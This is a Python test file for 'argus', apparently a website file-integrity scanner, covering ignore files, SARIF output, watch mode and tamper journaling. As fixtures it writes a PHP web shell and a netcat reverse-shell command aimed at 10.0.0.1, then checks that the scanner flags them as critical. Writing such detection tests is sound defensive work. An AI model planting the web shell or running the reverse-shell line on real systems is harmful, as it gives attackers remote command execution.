import json
import os
import unittest

from test_triage import Base

from argus import cli


class TestArgusIgnore(Base):
    def test_ignore_file_applies_at_seal_time(self):
        self.write(".argusignore", "# build junk\ncache/\n*.tmp\n")
        self.write("cache/blob.bin", "x")
        self.write("scratch.tmp", "x")
        code, out, _ = self.run_cli("init", str(self.root))
        self.assertIn("sealed 5 files", out)  # 4 site files + .argusignore itself

    def test_live_edit_cannot_hide_a_webshell(self):
        """Appending a pattern to .argusignore after sealing must not blind the scan."""
        self.write(".argusignore", "*.tmp\n")
        self.run_cli("init", str(self.root))
        self.write("uploads/x.php", "<?php system($_GET['c']); ?>\n")
        with open(self.root / ".argusignore", "a", encoding="utf-8") as fh:
            fh.write("uploads/*\n")
        code, out, _ = self.run_cli("scan", str(self.root), "--json")
        found = {f["path"]: f for f in json.loads(out)["findings"]}
        self.assertEqual(found["uploads/x.php"]["severity"], "critical")
        self.assertEqual(found[".argusignore"]["severity"], "high")


class TestSarif(Base):
    def test_sarif_document(self):
        self.run_cli("init", str(self.root))
        self.write("backdoor.sh", "nc -e /bin/sh 10.0.0.1 4444\n")
        self.write("about.html", "x")
        out = self.tmp / "argus.sarif"
        code, _, _ = self.run_cli("scan", str(self.root), "--sarif", str(out))
        self.assertEqual(code, cli.EXIT_DRIFT)
        doc = json.loads(out.read_text(encoding="utf-8"))
        self.assertEqual(doc["version"], "2.1.0")
        run = doc["runs"][0]
        rules = run["tool"]["driver"]["rules"]
        results = run["results"]
        self.assertEqual(len(results), 2)
        first = results[0]
        self.assertEqual(first["level"], "error")
        self.assertEqual(rules[first["ruleIndex"]]["id"], first["ruleId"])
        self.assertEqual(rules[first["ruleIndex"]]["properties"]["security-severity"], "9.5")
        self.assertEqual(first["locations"][0]["physicalLocation"]["artifactLocation"]["uri"], "backdoor.sh")

    def test_clean_sarif_has_no_results(self):
        self.run_cli("init", str(self.root))
        out = self.tmp / "clean.sarif"
        self.run_cli("scan", str(self.root), "--sarif", str(out))
        self.assertEqual(json.loads(out.read_text(encoding="utf-8"))["runs"][0]["results"], [])


class TestWatch(Base):
    def test_bounded_watch_reports_existing_drift(self):
        self.run_cli("init", str(self.root))
        self.write("backdoor.sh", "nc -e /bin/sh 10.0.0.1 4444\n")
        code, out, _ = self.run_cli("watch", str(self.root), "--ticks", "1", "--interval", "0")
        self.assertEqual(code, cli.EXIT_DRIFT)
        self.assertIn("backdoor.sh", out)
        self.assertIn("CRITICAL", out)

    def test_bounded_watch_clean(self):
        self.run_cli("init", str(self.root))
        code, _, _ = self.run_cli("watch", str(self.root), "--ticks", "2", "--interval", "0")
        self.assertEqual(code, cli.EXIT_CLEAN)


class TestFollowups(Base):
    def test_seal_break_during_watch_is_journaled(self):
        from unittest import mock

        from argus import journal
        from argus.seal import load_key

        self.run_cli("init", str(self.root))
        b = self.root / ".argus" / "baseline.json"

        def tamper(_seconds):  # the intruder edits the baseline between two ticks
            b.write_text(b.read_text().replace("index.php", "index.phq"))

        with mock.patch("argus.cli.time.sleep", tamper):
            code, _, err = self.run_cli(
                "watch", str(self.root), "--ticks", "3", "--interval", "0", "--deep-every", "1", "--realtime", "off"
            )
        self.assertEqual(code, cli.EXIT_HERMES)
        entries, problem = journal.verify(self.root / ".argus" / "journal.jsonl", load_key())
        self.assertIsNone(problem)
        self.assertEqual(entries[-1]["event"], "seal_broken")

    def test_accept_path_given_from_cwd(self):
        self.run_cli("init", str(self.root))
        self.write("about.html", "x")
        old = os.getcwd()
        os.chdir(self.tmp)
        try:
            code, out, _ = self.run_cli("accept", str(self.root), "www/about.html")
        finally:
            os.chdir(old)
        self.assertEqual(code, cli.EXIT_CLEAN)
        self.assertIn("updated  about.html", out)


class TestColor(Base):
    def test_force_color_and_no_color(self):
        self.run_cli("init", str(self.root))
        self.write("backdoor.sh", "nc -e /bin/sh 10.0.0.1 4444\n")
        os.environ.pop("NO_COLOR", None)
        os.environ["FORCE_COLOR"] = "1"
        try:
            _, colored, _ = self.run_cli("scan", str(self.root), "--no-journal")
            os.environ["NO_COLOR"] = "1"
            _, plain, _ = self.run_cli("scan", str(self.root), "--no-journal")
        finally:
            os.environ.pop("FORCE_COLOR", None)
            os.environ["NO_COLOR"] = "1"
        self.assertIn("\x1b[", colored)
        self.assertNotIn("\x1b[", plain)


if __name__ == "__main__":
    unittest.main()
